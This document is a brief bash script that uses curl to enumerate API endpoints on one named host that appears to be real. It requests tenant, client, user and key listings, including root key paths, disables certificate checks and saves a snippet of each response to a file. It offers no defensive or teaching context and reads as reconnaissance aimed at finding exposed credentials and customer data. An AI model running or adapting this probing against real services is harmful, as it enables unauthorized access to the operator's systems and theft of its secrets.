#!/bin/bash
o=out.txt; > $o
paths="/v2/enterprises /v2/tenants /v2/clients /v2/keys /v2/users/gcbank-smpp/tenants /v2/users/gcbank-smpp /v2/enterprises/messangi-group/users /v2/enterprises/messangi-group/tenants /v2/tenants/messangi-group /v2/tenants/messangi-group/users /v2/tenants/messangi-group/clients /v2/enterprises/messangi-group/clients /v2/clients/ogangiapi /v2/clients/ogangiapi/users /v2/clients/ogangiapi/keys /v2/enterprises/messangi-group/users/root/keys /v2/users/root/keys /v2/keys/root"
for p in $paths; do
  r=$(curl -sk --max-time 20 -o /tmp/b -w "%{http_code}" "https://elastic.messangi.me/kingslanding$p")
  echo "$p -> $r len=$(wc -c < /tmp/b) :: $(head -c 300 /tmp/b | tr -d '\n')" >> $o
done
cat $o
